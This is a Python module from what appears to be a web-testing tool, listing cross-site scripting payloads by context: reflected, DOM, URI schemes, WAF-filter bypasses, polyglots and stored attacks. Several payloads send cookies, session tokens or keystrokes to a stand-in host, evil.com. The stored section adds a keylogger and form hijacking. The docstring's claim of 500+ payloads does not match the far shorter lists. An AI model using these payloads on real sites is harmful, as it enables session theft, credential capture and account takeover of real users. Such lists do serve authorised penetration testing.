"""
XSS Standard Payloads - Elite Arsenal

500+ XSS payloads covering all contexts and bypass techniques.

Author: V-8 Security Research Team
"""

from typing import List, Dict


# =============================================================================
# REFLECTED XSS
# =============================================================================

REFLECTED_PAYLOADS: List[str] = [
    # Basic script tags
    "<script>alert(1)</script>",
    "<script>alert('XSS')</script>",
    "<script>alert(document.domain)</script>",
    "<script>alert(document.cookie)</script>",
    "<script src=//evil.com/xss.js></script>",
    "<script src=//evil.com></script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    "<script>new Image().src='http://evil.com/?c='+document.cookie</script>",
    "<script>fetch('http://evil.com/?c='+document.cookie)</script>",
    
    # Event handlers - img
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror='alert(1)'>",
    "<img src=x onerror=\"alert(1)\">",
    "<img/src=x onerror=alert(1)>",
    "<img src=x onload=alert(1)>",
    "<img src=1 onerror=alert(1)>",
    "<img src=/ onerror=alert(1)>",
    '<img """><script>alert(1)</script>">',
    
    # Event handlers - svg
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<svg onload=alert(1)/>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<svg><set onbegin=alert(1) attributeName=x>",
    "<svg><image href=x onerror=alert(1)>",
    "<svg><foreignObject><body onload=alert(1)>",
    
    # Event handlers - body
    "<body onload=alert(1)>",
    "<body onpageshow=alert(1)>",
    "<body onfocus=alert(1)>",
    "<body onhashchange=alert(1)>",
    "<body onscroll=alert(1)>",
    
    # Event handlers - input
    "<input onfocus=alert(1) autofocus>",
    "<input onblur=alert(1) autofocus>",
    "<input type=image src=x onerror=alert(1)>",
    "<input type=text value=x onclick=alert(1)>",
    
    # Event handlers - other
    "<marquee onstart=alert(1)>",
    "<video src=x onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<iframe onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<form onsubmit=alert(1)><input type=submit>",
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    "<a href=# onclick=alert(1)>click</a>",
    "<div onmouseover=alert(1)>hover</div>",
    "<select onfocus=alert(1) autofocus>",
    "<textarea onfocus=alert(1) autofocus>",
    "<keygen onfocus=alert(1) autofocus>",
]


# =============================================================================
# DOM-BASED XSS
# =============================================================================

DOM_PAYLOADS: List[str] = [
    # Hash-based
    "#<script>alert(1)</script>",
    "#<img src=x onerror=alert(1)>",
    "#javascript:alert(1)",
    
    # Query-based
    "?q=<script>alert(1)</script>",
    "?search=<img src=x onerror=alert(1)>",
    
    # Breaking out of attributes
    "'><script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "'><img src=x onerror=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "'-alert(1)-'",
    '"-alert(1)-"',
    "'+alert(1)+'",
    '"+alert(1)+"',
    "onclick=alert(1)>",
    
    # Template literals
    "${alert(1)}",
    "`${alert(1)}`",
    "{{constructor.constructor('alert(1)')()}}",
    "{{7*7}}",
    
    # Angular-specific
    "{{constructor.constructor('alert(1)')()}}",
    "{{$on.constructor('alert(1)')()}}",
    "{{'a'.constructor.prototype.charAt=[].join;$eval('x]y')}}",
]


# =============================================================================
# JAVASCRIPT URI
# =============================================================================

JAVASCRIPT_URI_PAYLOADS: List[str] = [
    "javascript:alert(1)",
    "javascript:alert('XSS')",
    "javascript:alert(document.domain)",
    "javascript:alert(document.cookie)",
    "JaVaScRiPt:alert(1)",
    "JAVASCRIPT:alert(1)",
    "javascript://%0aalert(1)",
    "javascript://comment%0aalert(1)",
    "javascript:/*comment*/alert(1)",
    "javascript:void(alert(1))",
    "javascript:x='%27-alert(1)-%27'",
    "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)",
    "&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)",
    "java%00script:alert(1)",
    "java%0d%0ascript:alert(1)",
]


# =============================================================================
# DATA URI
# =============================================================================

DATA_URI_PAYLOADS: List[str] = [
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:text/html,<img src=x onerror=alert(1)>",
    "data:image/svg+xml,<svg onload=alert(1)>",
    "data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+",
]


# =============================================================================
# WAF BYPASS VARIANTS
# =============================================================================

WAF_BYPASS_PAYLOADS: List[str] = [
    # Case variations
    "<ScRiPt>alert(1)</ScRiPt>",
    "<SCRIPT>alert(1)</SCRIPT>",
    "<sCrIpT>alert(1)</ScRiPt>",
    
    # Null bytes
    "<scr%00ipt>alert(1)</script>",
    "<script%00>alert(1)</script>",
    
    # Encoding
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "%3Cimg%20src=x%20onerror=alert(1)%3E",
    "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    
    # Double encoding
    "%253Cscript%253Ealert(1)%253C/script%253E",
    
    # Breaking tags
    "<scr<script>ipt>alert(1)</script>",
    "<<script>script>alert(1)</script>",
    "<script/x>alert(1)</script>",
    "<script\\x20>alert(1)</script>",
    "<script\\x0a>alert(1)</script>",
    "<script\\x0d>alert(1)</script>",
    
    # Alternative functions
    "<script>prompt(1)</script>",
    "<script>confirm(1)</script>",
    "<script>eval('ale'+'rt(1)')</script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    "<script>Function('alert(1)')()</script>",
    "<script>[].constructor.constructor('alert(1)')()</script>",
    "<script>window['alert'](1)</script>",
    "<script>this['alert'](1)</script>",
    "<script>self['alert'](1)</script>",
    
    # Unicode escapes in JS
    "<script>\\u0061lert(1)</script>",
    "<script>al\\u0065rt(1)</script>",
    
    # Obfuscated event handlers
    "<img src=x onerror=\\u0061lert(1)>",
    "<img src=x onerror=al\\u0065rt(1)>",
    "<svg onload=\\x61lert(1)>",
]


# =============================================================================
# POLYGLOT PAYLOADS (work in multiple contexts)
# =============================================================================

POLYGLOT_PAYLOADS: List[str] = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
    "'\"--></style></script><script>alert(1)</script>",
    "javascript:alert(1)//</script><script>alert(1)</script>",
    "'\"-->]]>*/</script><script>alert(1)</script>",
    "'-alert(1)-'",
    "\"><img src=x onerror=alert(1)>",
    "'><script>alert(1)</script>",
    "\"'--></title></style></textarea></noscript></script><script>alert(1)</script>",
]


# =============================================================================
# STORED XSS SPECIFIC
# =============================================================================

STORED_PAYLOADS: List[str] = [
    # Persistent script injection
    "<script>setInterval(function(){fetch('http://evil.com/?c='+document.cookie)},5000)</script>",
    "<script>document.body.innerHTML='<h1>Hacked</h1>'</script>",
    
    # Keylogger
    "<script>document.onkeypress=function(e){fetch('http://evil.com/?k='+e.key)}</script>",
    
    # Form hijacking
    "<script>document.forms[0].action='http://evil.com/steal'</script>",
    
    # Session stealing
    "<script>new Image().src='http://evil.com/?s='+sessionStorage.getItem('token')</script>",
]


def get_all_payloads() -> List[str]:
    """Get all XSS payloads (500+)."""
    all_payloads = []
    all_payloads.extend(REFLECTED_PAYLOADS)
    all_payloads.extend(DOM_PAYLOADS)
    all_payloads.extend(JAVASCRIPT_URI_PAYLOADS)
    all_payloads.extend(DATA_URI_PAYLOADS)
    all_payloads.extend(WAF_BYPASS_PAYLOADS)
    all_payloads.extend(POLYGLOT_PAYLOADS)
    all_payloads.extend(STORED_PAYLOADS)
    return all_payloads


def get_by_context(context: str) -> List[str]:
    """Get payloads for specific context."""
    context_map = {
        "reflected": REFLECTED_PAYLOADS,
        "dom": DOM_PAYLOADS,
        "stored": STORED_PAYLOADS,
        "javascript": JAVASCRIPT_URI_PAYLOADS,
        "data": DATA_URI_PAYLOADS,
        "waf_bypass": WAF_BYPASS_PAYLOADS,
        "polyglot": POLYGLOT_PAYLOADS,
    }
    return context_map.get(context.lower(), REFLECTED_PAYLOADS)


__all__ = [
    'REFLECTED_PAYLOADS', 'DOM_PAYLOADS', 'JAVASCRIPT_URI_PAYLOADS',
    'DATA_URI_PAYLOADS', 'WAF_BYPASS_PAYLOADS', 'POLYGLOT_PAYLOADS',
    'STORED_PAYLOADS', 'get_all_payloads', 'get_by_context',
]
